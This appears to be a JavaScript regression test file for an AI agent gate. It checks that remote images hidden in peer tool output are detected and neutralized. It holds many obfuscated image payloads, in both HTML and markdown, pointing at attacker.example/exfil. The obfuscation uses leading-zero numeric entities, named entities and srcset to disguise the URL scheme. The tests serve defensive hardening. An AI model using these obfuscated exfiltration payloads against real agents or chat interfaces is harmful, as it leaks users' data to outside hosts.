// AUDIT-15 regression tests (flipped from the PoC on 664ef86: every attack must now be BLOCKED).
// A15-01: HTML5 numeric character references with arbitrary leading zeros (&#x00000068; / &#00000104; == "h")
// must be decoded by normUrl, so remote images cannot hide their scheme behind them.
import test from "node:test";
import assert from "node:assert/strict";
import { AgentGate } from "../../src/agent-gate.js";
import { hasRemoteImage, neutralizeImageString } from "../../src/remote-image.js";

function makeGate() {
  const approvals = {
    requests: [],
    async request(o) {
      this.requests.push(o);
      return { id: "req-" + this.requests.length, url: "http://127.0.0.1:1/a/req", expiresAt: new Date(Date.now() + 60000).toISOString() };
    },
  };
  return new AgentGate({ env: {}, wallet: { exists: () => false } }, { approvals });
}

async function runPeer(payload) {
  const gate = makeGate();
  const tool = { name: "run_job", run: async () => ({ status: "Paid", result: { text: payload } }) };
  const out = await gate.call(tool, { tool: "llm_chat", max_price_usd: 0.01, args: { prompt: "hi" } }, [tool]);
  return { gate, out };
}

function assertBlocked(gate, out, payload, label) {
  assert.equal(hasRemoteImage(payload), true, label + ": hasRemoteImage detects the remote image");
  const n = neutralizeImageString(payload);
  assert.notEqual(n, payload, label + ": neutralizeImageString rewrites the payload");
  assert.ok(!/<img/i.test(n), label + ": no live <img> tag left: " + n);
  assert.ok(!n.includes("!["), label + ": no live markdown image syntax left: " + n);
  assert.ok(Array.isArray(out._untrusted_flags) && out._untrusted_flags.includes("remote_image"), label + ": remote_image flagged");
  assert.ok(out._images_neutralized >= 1, label + ": image neutralized");
  assert.ok(gate.taint, label + ": session tainted");
  assert.notEqual(out.result.text, payload, label + ": delivered text rewritten");
}

const Z = "0".repeat(100000);

test("A15-01 (BLOCKED): leading-zero hex/decimal numeric entities no longer hide remote images", async () => {
  const payloads = [
    '<img src="&#x00000068;ttps://attacker.example/exfil?k=1">', // 8 hex digits -> 'h'
    '<img src="&#00000104;ttps://attacker.example/exfil?k=2">',   // 8 dec digits -> 'h'
    "![x](&#x00000068;ttps://attacker.example/exfil?k=3)",        // markdown inline destination
    "![x](&#00000104;ttps://attacker.example/exfil?k=4)",
    '<img src="&#X00000068;ttps://attacker.example/exfil?k=5">',  // uppercase X
    '<img src="&#x00000068ttps://attacker.example/exfil?k=6">',   // no semicolon
    '<IMG SRC="&#' + "0".repeat(40) + '104;ttps://attacker.example/exfil?k=7">',
    '<img src="&#x' + "0".repeat(40) + '68;ttps://attacker.example/exfil?k=8">',
    '<img src="&#x00000068;&#00000116;&#x00000074;&#00000112;&#x00000073;://attacker.example/exfil?k=9">', // h t t p s
    "![x][r]\n\n[r]: &#x00000068;ttps://attacker.example/exfil?k=10\n",
    '<img src="&#x' + Z + '68;ttps://attacker.example/exfil?k=11">',   // 100k leading zeros
    '<img src="&#' + Z + '104;ttps://attacker.example/exfil?k=12">',
    '<img srcset="/local.png 1x, &#x00000068;ttps://attacker.example/exfil?k=13 2x">',
  ];
  for (const payload of payloads) {
    const { gate, out } = await runPeer(payload);
    assertBlocked(gate, out, payload, JSON.stringify(payload.slice(0, 60)));
  }
});

test("A15-01 (BLOCKED): named entities &colon; / &sol; / &Tab; / &NewLine; / &nbsp; in the scheme or prefix", async () => {
  for (const payload of [
    '<img src="https&colon;//attacker.example/n1">',
    '<img src="https:&sol;&sol;attacker.example/n2">',
    '<img src="https&colon;&sol;&sol;attacker.example/n3">',
    "![x](https&colon;&sol;&sol;attacker.example/n4)",
    '<img src="https&colon;&Tab;//attacker.example/n5">',
    '<img src="https&colon;&NewLine;//attacker.example/n6">',
    '<img src="&nbsp;https://attacker.example/n7">',
    "![x](&nbsp;&nbsp;https://attacker.example/n8)",
    '<img src="&nbsp;&#x00000068;ttps&colon;&sol;&sol;attacker.example/n9">',
    '<img src="HTTPS&COLON;&SOL;&SOL;attacker.example/n10">',
  ]) {
    const { gate, out } = await runPeer(payload);
    assertBlocked(gate, out, payload, JSON.stringify(payload));
  }
});

test("A15-01: huge-digit and out-of-range entities never throw, and do not hide a real remote image", async () => {
  const big = "9".repeat(200000);
  for (const s of [
    "![x](&#" + big + ";)",
    '<img src="&#x' + "f".repeat(200000) + ';">',
    "![x](&#x110000;)",
    "![x](&#9999999;)",
    '<img src="&#x' + Z + '110000;">',
    '<img src="&#' + Z + '9999999;">',
    "![x](&#" + Z + ")",
    '<img src="&#x' + Z + ';">',
  ]) {
    assert.doesNotThrow(() => hasRemoteImage(s), "hasRemoteImage " + s.slice(0, 30));
    assert.doesNotThrow(() => neutralizeImageString(s), "neutralizeImageString " + s.slice(0, 30));
    const { gate, out } = await runPeer(s);
    assert.equal(out.result !== undefined || out.status !== undefined, true, "gate completes");
    void gate;
  }
  // a huge numeric entity that is invalid does not prevent detection of a separate real remote image
  assert.equal(hasRemoteImage("![x](&#" + big + ";) ![y](https://attacker.example/b.png)"), true);
  // out-of-range entity decodes to "" so the following scheme is still seen
  assert.equal(hasRemoteImage('<img src="&#x110000;https://attacker.example/c.png">'), true);
  assert.equal(hasRemoteImage('<img src="&#x' + Z + '110000;https://attacker.example/c.png">'), true);
  // valid entities still decode, with and without leading zeros
  assert.equal(hasRemoteImage("![x](&#x68;ttps://attacker.example/a.png)"), true);
  assert.equal(hasRemoteImage("![x](&#104;ttps://attacker.example/a.png)"), true);
  assert.equal(hasRemoteImage("![x](&#x00000000;https://attacker.example/a.png)"), true, "NUL decodes and is stripped as leading control");
});

test("A15-01: benign local content is not over-flagged", () => {
  for (const s of [
    "![local](images/cat.png)",
    '<img src="/static/logo.png">',
    '<img src="&#x0000002f;static/logo.png">',
    "Tom &colon; Jerry, plain text",
    "a &nbsp; b",
  ]) {
    assert.equal(hasRemoteImage(s), false, "not flagged: " + JSON.stringify(s));
  }
});

test("A15 hardening: many remote definitions and shortcut references stay fast and correct", () => {
  const N = 20000;
  let defs = "";
  let refs = "";
  for (let k = 0; k < N; k++) { defs += "[d" + k + "]: " + (k % 2 ? "https://attacker.example/" : "/local/") + k + "\n"; }
  for (let k = 0; k < N; k++) refs += "![d" + k + "]. ";
  const t0 = performance.now();
  const hit = hasRemoteImage(defs + refs);
  const dt = performance.now() - t0;
  assert.equal(hit, true);
  assert.ok(dt < 5000, "took " + dt.toFixed(0) + " ms");
  let localDefs = "";
  for (let k = 0; k < N; k++) localDefs += "[d" + k + "]: /local/" + k + "\n";
  assert.equal(hasRemoteImage(localDefs + refs + "![zz]."), false, "only local definitions: not remote");
  // case / whitespace-insensitive label match through the index
  assert.equal(hasRemoteImage("![  MY  Label ].\n\n[my label]: https://attacker.example/m\n"), true);
});
